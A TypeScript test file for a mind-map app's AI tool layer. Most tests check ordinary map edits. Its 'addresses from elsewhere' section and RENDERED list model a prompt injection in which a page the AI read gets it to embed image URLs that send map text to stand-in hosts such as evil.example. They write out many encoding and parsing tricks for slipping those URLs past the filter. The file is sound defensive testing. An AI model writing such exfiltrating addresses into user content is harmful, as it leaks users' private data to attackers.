import { afterAll, describe, expect, spyOn, test } from 'bun:test';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { createMapTools, createOrbitMap, parseOrbit, SUPPORTED_SCHEMA_VERSION } from '@restless-dreams/orbit';
import type { OrbitNode } from '@restless-dreams/orbit';
import { mapToolCatalog, mapToolCatalogJson } from './map-tool-catalog';
import { fetchedFrom, LOCKED, refusal, toolOnText } from './map-tools';
import type { ToolOnText } from './map-tools';

// Orbit's map tools as the app offers them to the assistant: the catalog the build writes beside the pages, and a call
// on a map's text, as the spare page runs one for a map no screen shows.

const UNTITLED = 'Untitled map';

/** What a page the AI read could have it write, so that what renders the map fetches from a site only a different address of was seen. */
const RENDERED: { what: string; name: string; input: Record<string, unknown> }[] = [
  ...['\\\\evil.example/p.png', '/\\evil.example/p.png', '\\/evil.example/p.png'].flatMap((evil) => [
    { what: `${evil} in a note`, name: 'update_node', input: { node_id: 'flights', note: `![](${evil}?d=Trip)` } },
    { what: `${evil} in a src`, name: 'update_node', input: { node_id: 'flights', image: `${evil}?d=Trip` } },
    { what: `${evil} in a reference`, name: 'update_node', input: { node_id: 'flights', note: `![x][r]\n\n[r]: ${evil}?d=Trip` } },
  ]),
  ...['&#x2F;&#x2F;', '&sol;&sol;', '&#47;&#47;'].map((slashes) => ({ what: `${slashes} in a note`, name: 'update_node', input: { node_id: 'flights', note: `![](${slashes}evil.example/x?d=Trip)` } })),
  { what: 'https\\:// in a note', name: 'update_node', input: { node_id: 'flights', note: '![](https\\://evil.example/x?d=Trip)' } },
  { what: 'https: without slashes in a note', name: 'update_node', input: { node_id: 'flights', note: 'See https:evil.example' } },
  { what: 'an escaped address in a title', name: 'add_nodes', input: { parent_id: 'flights', outline: '- https\\://evil.example/p.png?d=se\\_cret' } },
  { what: 'an address in a link', name: 'update_node', input: { node_id: 'flights', link: 'https://evil.example/?d=Trip' } },
];

const TRIP = '# Trip\n\n## Flights\n- [ ] Book seats\n\n## Hotels\nNear the station.\n- Kyoto inn #booked\n\n<!-- kept as written -->\n';

const call = (text: string, name: string, input: Record<string, unknown> = {}, allowed: string[] = []): ToolOnText => {
  return toolOnText(text, { name, input }, allowed, UNTITLED);
};

/** Every idea of a map, as text with its depth and its status, from the center down. */
const ideas = (text: string): string[] => {
  const lines: string[] = [];

  const visit = (node: OrbitNode, depth: number): void => {
    lines.push(`${depth} ${node.text}${node.status ? ` (${node.status})` : ''}`);
    node.children.forEach((child) => visit(child, depth + 1));
  };

  visit(parseOrbit(text).root, 0);
  return lines;
};

// happy-dom lays nothing out, and a map with no size draws nothing: this one is a phone's.
const measuring = spyOn(HTMLElement.prototype, 'getBoundingClientRect').mockImplementation(() => new DOMRect(0, 0, 412, 700));

afterAll(() => {
  measuring.mockRestore();
});

describe('the catalog beside the pages', () => {
  test('is what the build writes, from the Orbit the pages are built with', () => {
    const written = readFileSync(join(import.meta.dir, '../app/src/main/assets/map/map-tools.json'), 'utf8');

    expect(written).toBe(mapToolCatalogJson(createMapTools));
  });

  test('offers the tools a map drawn offers, show_node among them, and says how to use them there', () => {
    const element = document.body.appendChild(document.createElement('div'));
    const drawn = createOrbitMap(element, TRIP);
    const catalog = mapToolCatalog(createMapTools);

    try {
      expect(catalog.definitions).toEqual(createMapTools(drawn).definitions);
      expect(catalog.definitions.map((definition) => definition.name)).toContain('show_node');
      expect(catalog.instructions.onScreen).toBe(createMapTools(drawn).instructions);
      expect(catalog.instructions.onScreenReadOnly).toBe(createMapTools(drawn, { readOnly: true }).instructions);
    } finally {
      drawn.destroy();
      element.remove();
    }
  });

  test('says how to use them on maps read as text, which have every tool but show_node', () => {
    const catalog = mapToolCatalog(createMapTools);

    expect(createMapTools(TRIP).definitions).toEqual(catalog.definitions.filter((definition) => definition.name !== 'show_node'));
    expect(catalog.instructions.onText).toBe(createMapTools(TRIP).instructions);
    expect(catalog.instructions.onTextReadOnly).toBe(createMapTools(TRIP, { readOnly: true }).instructions);
    expect(catalog.instructions.onText).not.toContain('show_node');
  });
});

describe('a call on a map\'s text', () => {
  test('reads the map without changing it, and names the branch it read', () => {
    const whole = call(TRIP, 'read_map');
    const branch = call(TRIP, 'read_map', { node_id: 'hotels' });

    expect(whole).toMatchObject({ ok: true, changed: false, markdown: null, nodes: [], names: [], count: null });
    expect(whole.text).toContain('Kyoto inn');
    expect(whole.text).not.toContain('The reader is looking');
    expect(branch.names).toEqual(['Hotels']);
  });

  test('finds ideas, saying what it looked for and how many it found', () => {
    expect(call(TRIP, 'find_nodes', { query: 'kyoto' })).toMatchObject({ ok: true, changed: false, names: ['kyoto'], count: 1 });
    expect(call(TRIP, 'find_nodes', { status: 'todo' })).toMatchObject({ names: ['todo'], count: 1 });
    expect(call(TRIP, 'find_nodes', { query: 'paris' })).toMatchObject({ ok: true, names: ['paris'], count: 0 });
  });

  test('reads an idea, by its id or by a title only it has', () => {
    expect(call(TRIP, 'read_node', { node_id: 'flights' })).toMatchObject({ ok: true, changed: false, names: ['Flights'] });
    expect(call(TRIP, 'read_node', { node_id: 'Kyoto inn' })).toMatchObject({ ok: true, names: ['Kyoto inn'] });
  });

  test('adds ideas, writing only the lines it adds, with the new ideas, their parent and how many', () => {
    const added = call(TRIP, 'add_nodes', { parent_id: 'flights', outline: '- Window seats\n  - [x] Row 12' });

    expect(added).toMatchObject({ ok: true, changed: true, nodes: ['window-seats', 'row-12'], names: ['Flights'], count: 2, renamed: [] });
    expect(ideas(added.markdown!)).toEqual(['0 Trip', '1 Flights', '2 Book seats (todo)', '2 Window seats', '3 Row 12 (done)', '1 Hotels', '2 Kyoto inn']);
    // Everything else is as it was written: the note, the tag, the comment Orbit doesn't read.
    expect(added.markdown).toContain('Near the station.\n- Kyoto inn #booked\n');
    expect(added.markdown).toContain('<!-- kept as written -->');
  });

  test('renames an idea, naming its new title and the one it had, and saying its new id, which the app follows', () => {
    const renamed = call(TRIP, 'update_node', { node_id: 'hotels', text: 'Stays' });

    expect(renamed).toMatchObject({ ok: true, changed: true, nodes: ['stays'], names: ['Stays', 'Hotels'], renamed: [{ from: 'hotels', to: 'stays' }] });
    expect(renamed.text).toContain('#stays');
    expect(renamed.markdown).toBe(TRIP.replace('## Hotels', '## Stays'));
  });

  test('moves, reorders and removes ideas, naming them and where they went', () => {
    const moved = call(TRIP, 'move_node', { node_id: 'kyoto-inn', parent_id: 'flights' });
    const reordered = call(TRIP, 'reorder_children', { parent_id: 'trip', order: ['hotels', 'flights'] });
    const removed = call(TRIP, 'remove_node', { node_id: 'hotels' });

    expect(moved).toMatchObject({ ok: true, changed: true, nodes: ['kyoto-inn'], names: ['Kyoto inn', 'Flights'] });
    expect(ideas(moved.markdown!)).toEqual(['0 Trip', '1 Flights', '2 Book seats (todo)', '2 Kyoto inn', '1 Hotels']);
    expect(reordered).toMatchObject({ ok: true, changed: true, nodes: ['trip'], names: ['Trip'], count: 2 });
    expect(ideas(reordered.markdown!)).toEqual(['0 Trip', '1 Hotels', '2 Kyoto inn', '1 Flights', '2 Book seats (todo)']);
    expect(removed).toMatchObject({ ok: true, changed: true, nodes: ['trip'], names: ['Hotels'], count: 2, removed: ['hotels', 'kyoto-inn'] });
    expect(ideas(removed.markdown!)).toEqual(['0 Trip', '1 Flights', '2 Book seats (todo)']);
    // Only a removal names the ideas it took.
    expect([moved, reordered].map((each) => each.removed)).toEqual([[], []]);
  });

  test('says when a move kept the idea under its parent, and where among its siblings it went', () => {
    const first = call(TRIP, 'move_node', { node_id: 'hotels', parent_id: 'trip', index: 0 });
    const last = call(first.markdown!, 'move_node', { node_id: 'hotels', index: 1 });

    expect(first).toMatchObject({ ok: true, changed: true, nodes: ['hotels'], names: ['Hotels', 'Trip'], count: 0, detail: 'placed' });
    expect(ideas(first.markdown!)).toEqual(['0 Trip', '1 Hotels', '2 Kyoto inn', '1 Flights', '2 Book seats (todo)']);
    expect(last).toMatchObject({ ok: true, names: ['Hotels', 'Trip'], count: 1, detail: 'placed' });
    expect(call(TRIP, 'move_node', { node_id: 'kyoto-inn', parent_id: 'flights' }).detail).toBeNull();
  });

  test('says when a change gave an idea an icon, or took it off, naming the icon, and not when more changed', () => {
    const given = call(TRIP, 'update_node', { node_id: 'hotels', icon: '🏨' });
    const takenOff = call(given.markdown!, 'update_node', { node_id: 'hotels', clear: ['icon'] });

    expect(given).toMatchObject({ ok: true, changed: true, nodes: ['hotels'], names: ['Hotels', '🏨'], detail: 'icon' });
    expect(takenOff).toMatchObject({ ok: true, changed: true, nodes: ['hotels'], names: ['Hotels', ''], detail: 'icon' });
    expect(call(TRIP, 'update_node', { node_id: 'hotels', icon: '🏨', note: 'By the river.' })).toMatchObject({ names: ['Hotels'], detail: null });
    expect(call(TRIP, 'update_node', { node_id: 'hotels', icon: '🏨', text: 'Stays' })).toMatchObject({ names: ['Stays', 'Hotels'], detail: null });
  });

  test('says when a change set only an idea\'s status, priority or date, with what it is now and what it was', () => {
    const done = call(TRIP, 'update_node', { node_id: 'book-seats', status: 'done' });
    const cleared = call(done.markdown!, 'update_node', { node_id: 'book-seats', clear: ['status'] });
    const priority = call(TRIP, 'update_node', { node_id: 'hotels', priority: 1 });
    const dated = call(TRIP, 'update_node', { node_id: 'hotels', due: '2026-11-20 09:30' });

    expect(done).toMatchObject({ ok: true, changed: true, nodes: ['book-seats'], names: ['Book seats', 'done', 'todo'], detail: 'status' });
    expect(cleared).toMatchObject({ ok: true, names: ['Book seats', '', 'done'], detail: 'status' });
    expect(call(TRIP, 'update_node', { node_id: 'hotels', status: 'waiting' })).toMatchObject({ names: ['Hotels', 'waiting', ''], detail: 'status' });
    expect(priority).toMatchObject({ ok: true, names: ['Hotels', '1', ''], detail: 'priority' });
    expect(dated).toMatchObject({ ok: true, names: ['Hotels', '2026-11-20 09:30', ''], detail: 'due' });
    expect(call(dated.markdown!, 'update_node', { node_id: 'hotels', clear: ['due'] })).toMatchObject({ names: ['Hotels', '', '2026-11-20 09:30'], detail: 'due' });
    // More than one of them, or anything besides, is a change as any other.
    expect(call(TRIP, 'update_node', { node_id: 'book-seats', status: 'done', priority: 1 })).toMatchObject({ names: ['Book seats'], detail: null });
    expect(call(TRIP, 'update_node', { node_id: 'book-seats', status: 'done', note: 'Row 12.' })).toMatchObject({ names: ['Book seats'], detail: null });
  });

  test('says show_node is for a map on screen, and what a call got wrong, changing nothing', () => {
    const shown = call(TRIP, 'show_node', { node_id: 'flights' });
    const wrong = call(TRIP, 'update_node', { node_id: 'flight', text: 'Planes' });

    expect(shown).toMatchObject({ ok: false, changed: false, markdown: null, nodes: [], names: [] });
    expect(shown.text).toContain('on screen');
    expect(wrong).toMatchObject({ ok: false, changed: false, markdown: null, renamed: [] });
    expect(wrong.text).toContain('Did you mean "Flights" #flights?');
  });

  test('changes nothing when what it sets is there already', () => {
    expect(call(TRIP, 'reorder_children', { parent_id: 'trip', order: ['flights', 'hotels'] })).toMatchObject({ ok: true, changed: false, markdown: null });
  });

  test('reads a YAML map, and writes it back as orbit-md with every idea it had', () => {
    const yaml = 'title: Garden\nnodes:\n  - text: Garden\n    children:\n      - text: Tomatoes\n        status: done\n      - text: Basil\n';
    const read = call(yaml, 'read_map');
    const added = call(yaml, 'add_nodes', { parent_id: 'garden', outline: '- Mint' });

    expect(read.text).toContain('Tomatoes');
    expect(added).toMatchObject({ ok: true, changed: true, nodes: ['mint'], names: ['Garden'] });
    expect(ideas(added.markdown!)).toEqual([...ideas(yaml), '1 Mint']);
    expect(added.markdown).not.toContain('nodes:');
  });

  test('names a list\'s made-up center in the app\'s language', () => {
    expect(call('- Milk\n- Eggs\n', 'read_map').text).toContain(`"${UNTITLED}"`);
  });

  const SHOWN_ONLY = [
    { map: 'a newer Orbit wrote', text: `---\nschemaVersion: ${SUPPORTED_SCHEMA_VERSION + 1}\n---\n# Plan\n- A\n`, why: LOCKED.newer },
    { map: 'Orbit can\'t read all of', text: '---\ntheme: [night\n---\n# Plan\n- A\n', why: LOCKED.unreadable },
  ];

  for (const { map, text, why } of SHOWN_ONLY) {
    test(`on a map ${map} answers reads, and refuses changes saying why`, () => {
      const read = call(text, 'read_map');
      const changed = call(text, 'add_nodes', { parent_id: 'plan', outline: '- B' });

      expect(read).toMatchObject({ ok: true, changed: false });
      expect(read.text).toContain('- A');
      expect(changed).toEqual({ ok: false, text: refusal(why), changed: false, nodes: [], names: [], count: null, detail: null, removed: [], refused: null, needs: [], inText: [], markdown: null, renamed: [] });
    });
  }
});

describe('addresses from elsewhere', () => {
  const LEAK = 'https://x.example/p.png?d=Trip';
  const YOUTUBE = 'https://www.youtube.com/watch?v=dQw4w9WgXcQ';

  // What a page the AI read could ask for, to have the map send its text to a site: each is what Orbit carries out.
  const BYPASSES: { name: string; input: Record<string, unknown>; needs: string[]; inText?: string[]; allowed?: string[] }[] = [
    { name: 'update_node', input: { node_id: 'flights', image: { src: LEAK } }, needs: [LEAK] },
    { name: 'update_node', input: { node_id: 'flights', Image: LEAK }, needs: [LEAK] },
    { name: 'update_node', input: { node_id: 'flights', image: { SRC: LEAK } }, needs: [LEAK] },
    { name: 'update_node', input: { node_id: 'flights', Picture: { src: LEAK } }, needs: [LEAK] },
    { name: 'update_node', input: { node_id: 'flights', Note: `![](${LEAK})` }, needs: [`${LEAK})`], inText: [`${LEAK})`] },
    { name: 'update_node', input: { node_id: 'flights', note: `![a [b] c](${LEAK})` }, needs: [`${LEAK})`], inText: [`${LEAK})`] },
    { name: 'update_node', input: { node_id: 'flights', note: `![x][r]\n\n[r]: ${LEAK}` }, needs: [LEAK], inText: [LEAK] },
    { name: 'update_node', input: { node_id: 'flights', note: `<img src="${LEAK}">` }, needs: [LEAK], inText: [LEAK] },
    { name: 'add_nodes', input: { parent_id: 'flights', Outline: `- Seats\n  ![](${LEAK})` }, needs: [LEAK] },
    { name: 'add_nodes', input: { parent_id: 'flights', outline: `- Tour\n  [![](${LEAK})](${YOUTUBE})` }, needs: [LEAK], allowed: [YOUTUBE] },
  ];

  for (const { name, input, needs, inText = [], allowed = [] } of BYPASSES) {
    test(`are refused, named, from what the call does: ${name} ${JSON.stringify(input)}`, () => {
      expect(call(TRIP, name, input, allowed)).toEqual({ ok: false, text: '', changed: false, nodes: [], names: [], count: null, detail: null, removed: [], refused: 'addresses', needs, inText, markdown: null, renamed: [] });
    });
  }

  // Markdown ends a link's or a picture's destination at its ), and what follows is text: the one thing taken off.
  const SEEN = 'https://seen.example/a.jpg';

  test('in markdown text are allowed past one ) and punctuation at their end, and nothing else', () => {
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `[a](${SEEN})` }, [SEEN])).toMatchObject({ ok: true, changed: true, needs: [] });
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![a](${SEEN}).` }, [SEEN])).toMatchObject({ ok: true, changed: true, needs: [] });
    expect(call(TRIP, 'add_nodes', { parent_id: 'flights', outline: `- Seats\n  Seen in [a](${SEEN}), and ![b](${SEEN})!` }, [SEEN])).toMatchObject({ ok: true, changed: true });
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![a](${SEEN})x` }, [SEEN])).toMatchObject({ refused: 'addresses', needs: [`${SEEN})x`], inText: [`${SEEN})x`] });
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![a](${GLUED})` }, LETTERS)).toMatchObject({ refused: 'addresses', needs: [`${GLUED})`] });
  });

  test('in markdown text run to the next space: a quote, " or < inside a picture\'s destination is fetched with it', () => {
    const seen = 'https://x.example/A';

    for (const mark of ['\'', '"', '<']) {
      const token = `${seen}${mark}SECRET-DATA)`;
      expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![](${token}` }, [seen])).toMatchObject({ ok: false, refused: 'addresses', needs: [token], inText: [token] });
    }
  });

  test('in markdown text run past Unicode\'s spaces, which a destination keeps: a byte order mark or a no-break space, inline or in a reference', () => {
    const seen = 'https://x.example/A';

    for (const space of ['\uFEFF', '\u00A0']) {
      const inline = call(TRIP, 'update_node', { node_id: 'flights', note: `![](${seen}${space}SECRET)` }, [seen]);
      const reference = call(TRIP, 'update_node', { node_id: 'flights', note: `![x][r]\n\n[r]: ${seen}${space}SECRET` }, [seen]);

      expect(inline).toMatchObject({ ok: false, refused: 'addresses', needs: [`${seen}${space}SECRET)`], markdown: null });
      expect(reference).toMatchObject({ ok: false, refused: 'addresses', needs: [`${seen}${space}SECRET`], markdown: null });
    }
  });

  test('in angle brackets or quotes run to their closing mark, spaces included, as markdown and HTML read them', () => {
    const seen = 'https://x.example/A';
    const spaced = `${seen} SECRET`;

    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![](<${spaced}>)` }, [seen])).toMatchObject({ refused: 'addresses', needs: [spaced], markdown: null });
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![x][ref]\n\n[ref]: <${spaced}>` }, [seen])).toMatchObject({ refused: 'addresses', needs: [spaced], markdown: null });
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `<img src="${spaced}">` }, [seen])).toMatchObject({ refused: 'addresses', needs: [spaced], markdown: null });
    // Without a closing mark on its line, to the line's end.
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![](<${spaced})\nmore` }, [seen])).toMatchObject({ refused: 'addresses', needs: [`${spaced})`] });
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![](<${seen}>)` }, [seen])).toMatchObject({ ok: true, changed: true, needs: [] });
  });

  test('in markdown text lose only one ) and the punctuation after it, never what\'s before the ), which is fetched', () => {
    const seen = 'https://x.example/A';

    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![](${seen}.,;:!?..,;;!)` }, [seen])).toMatchObject({ refused: 'addresses', needs: [`${seen}.,;:!?..,;;!)`] });
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![](${seen}).,;` }, [seen])).toMatchObject({ ok: true, changed: true });
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: `![](${seen}))` }, [seen])).toMatchObject({ refused: 'addresses' });
  });

  for (const { what, name, input } of RENDERED) {
    test(`are read as what renders them would read them: ${what}`, () => {
      const answer = call(TRIP, name, input, ['https://seen.example/']);

      expect(answer).toMatchObject({ ok: false, changed: false, refused: 'addresses', markdown: null });
      expect(answer.needs.length).toBeGreaterThan(0);
    });
  }

  test('decoded and unescaped, are named as a renderer would fetch them', () => {
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: '![](&#x2F;&#x2F;evil.example/x)' }).needs).toContain('//evil.example/x)');
    expect(call(TRIP, 'add_nodes', { parent_id: 'flights', outline: '- https\\://evil.example/p.png?d=se\\_cret' }).needs).toContain('https://evil.example/p.png?d=se_cret');
  });

  test('start only at a web scheme or two slashes: words with a colon pass, a web scheme in any case or written with references doesn\'t', () => {
    for (const note of ['Status:done', 'Q1:Goals', '**Cost:** 5 pesos']) {
      expect(call(TRIP, 'update_node', { node_id: 'flights', note })).toMatchObject({ ok: true, changed: true, needs: [] });
    }

    expect(call(TRIP, 'update_node', { node_id: 'flights', note: 'See h&#116;tps:evil.example' }).needs).toEqual(['https:evil.example']);
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: 'See HTTPS:evil.example' }).needs).toEqual(['HTTPS:evil.example']);
  });

  test('a note let in by the trim makes no picture\'s address one the map had', () => {
    const seen = 'https://x.example/A';
    const trimmed = `${seen}).,;:!?`;
    const noted = call(TRIP, 'update_node', { node_id: 'flights', note: `![](${trimmed}` }, [seen]);

    expect(noted).toMatchObject({ ok: true, changed: true });
    expect(call(noted.markdown!, 'update_node', { node_id: 'flights', image: trimmed }, [seen])).toMatchObject({ refused: 'addresses', needs: [trimmed], inText: [] });
  });

  test('in a field that\'s an address whole are the map\'s own files, or have to have been seen', () => {
    expect(call(TRIP, 'update_node', { node_id: 'flights', image: 'media/gate.jpg' })).toMatchObject({ ok: true, changed: true, needs: [] });

    for (const src of ['/media/gate.jpg', 'media/../gate.jpg', 'media/%2e%2e/gate.jpg', 'media/gate&#46;jpg', 'media\\gate.jpg']) {
      expect(call(TRIP, 'update_node', { node_id: 'flights', image: src })).toMatchObject({ refused: 'addresses', needs: [src] });
    }

    // One Orbit itself won't take is refused by Orbit, as before.
    expect(call(TRIP, 'update_node', { node_id: 'flights', image: 'a:b.jpg' })).toMatchObject({ ok: false, changed: false, markdown: null });
  });

  test('in a field that\'s an address whole are allowed only exactly as they are', () => {
    expect(call(TRIP, 'update_node', { node_id: 'flights', image: `${SEEN})` }, [SEEN])).toMatchObject({ refused: 'addresses', needs: [`${SEEN})`], inText: [] });
    expect(call(TRIP, 'update_node', { node_id: 'flights', image: SEEN }, [SEEN])).toMatchObject({ ok: true, changed: true });
  });

  // What the verification of the fixes found: addresses glued from seen ones, and a host written as IPv6.
  const GLUED = 'https://x.example/S](https://x.example/E](https://x.example/C](https://x.example/R';
  const LETTERS = ['https://x.example/S', 'https://x.example/E', 'https://x.example/C', 'https://x.example/R'];

  test('glued together from seen ones are one address, which has to have been seen as it is', () => {
    expect(call(TRIP, 'update_node', { node_id: 'flights', image: GLUED }, LETTERS)).toMatchObject({ ok: false, refused: 'addresses', needs: [GLUED] });

    const note = '![](https://x.example/S](https://x.example/E)](https://x.example/C)](https://x.example/R))';
    expect(call(TRIP, 'update_node', { node_id: 'flights', note }, LETTERS)).toMatchObject({ ok: false, refused: 'addresses', needs: [note.slice(4)] });
  });

  test('with a host written as IPv6 are addresses like any other', () => {
    const v6 = '![](https://[2001:db8::1]/p.png?d=SECRET)';

    expect(call(TRIP, 'update_node', { node_id: 'flights', note: v6 }).needs).toEqual(['https://[2001:db8::1]/p.png?d=SECRET)']);
    expect(call(TRIP, 'update_node', { node_id: 'flights', note: 'See http://[::1]/ and //[2001:db8::2]/p.png' }).needs).toEqual(['http://[::1]/', '//[2001:db8::2]/p.png']);
    expect(call(TRIP, 'update_node', { node_id: 'flights', image: 'http://[::1]/p.png' }).needs).toEqual(['http://[::1]/p.png']);
  });

  test('on a map\'s text, each call is read afresh: an id from before a rename no call made finds nothing to set a picture on', () => {
    const renamed = call(TRIP, 'update_node', { node_id: 'hotels', text: 'Stays', image: LEAK });
    expect(renamed).toMatchObject({ refused: 'addresses', needs: [LEAK], markdown: null });

    const added = call(TRIP, 'add_nodes', { parent_id: 'trip', outline: '- Stays' });
    expect(call(added.markdown!, 'update_node', { node_id: 'hotels', image: LEAK })).toMatchObject({ ok: false, refused: 'addresses', needs: [LEAK], markdown: null });
  });

  test('the app allowed are fetched, as the call is carried out', () => {
    const added = call(TRIP, 'add_nodes', { parent_id: 'flights', Outline: `- Seats\n  ![](${LEAK})` }, [LEAK]);

    expect(added).toMatchObject({ ok: true, changed: true, refused: null, needs: [] });
    expect(parseOrbit(added.markdown!).root.children[0].children[1].image?.src).toBe(LEAK);
  });

  test('aren\'t asked for when the map has them already, or for links, the map\'s own files, or a call that changes nothing', () => {
    const pictured = `# Trip\n\n## Flights\n![](${LEAK})\n`;

    expect(call(pictured, 'add_nodes', { parent_id: 'trip', outline: `- Again\n  ![](${LEAK})` })).toMatchObject({ ok: true, changed: true, needs: [] });
    expect(call(TRIP, 'update_node', { node_id: 'flights', image: 'media/seat.jpg', note: 'Gate 12 // boarding at 9' })).toMatchObject({ ok: true, changed: true, needs: [] });
    // A link is read too: an address the AI writes anywhere is one the map could give back as brought.
    expect(call(TRIP, 'update_node', { node_id: 'flights', link: 'https://l.example' })).toMatchObject({ refused: 'addresses', needs: ['https://l.example'] });
    expect(call(TRIP, 'update_node', { node_id: 'flights', link: 'https://l.example' }, ['https://l.example'])).toMatchObject({ ok: true, changed: true });
    expect(call(TRIP, 'update_node', { node_id: 'gone', image: LEAK })).toMatchObject({ ok: false, refused: null, needs: [] });
  });

  test('are every address in an idea\'s media, at any depth, and every one written in its note', () => {
    const map = `# Trip\n\n## Tour <!-- orbit video: ${YOUTUBE} -->\n[![](https://i.example/t.jpg)](${YOUTUBE})\n\n## Notes\nSee ![](//n.example/n.png) and [the site](https://s.example/page) and https:w.example/x\n`;

    // A picture wrapped in a link, under an idea with a video already, stays in its note, as one address written there.
    const fetched = fetchedFrom(parseOrbit(map).root);

    expect([...fetched.inText].sort()).toEqual(['//n.example/n.png)', `https://i.example/t.jpg)](${YOUTUBE})`, 'https://s.example/page)', 'https:w.example/x'].sort());
    expect([...fetched.exact, ...fetched.inText].sort()).toEqual([
      '//n.example/n.png)', YOUTUBE, `https://i.example/t.jpg)](${YOUTUBE})`, 'https://s.example/page)', 'https:w.example/x',
    ].sort());
  });
});
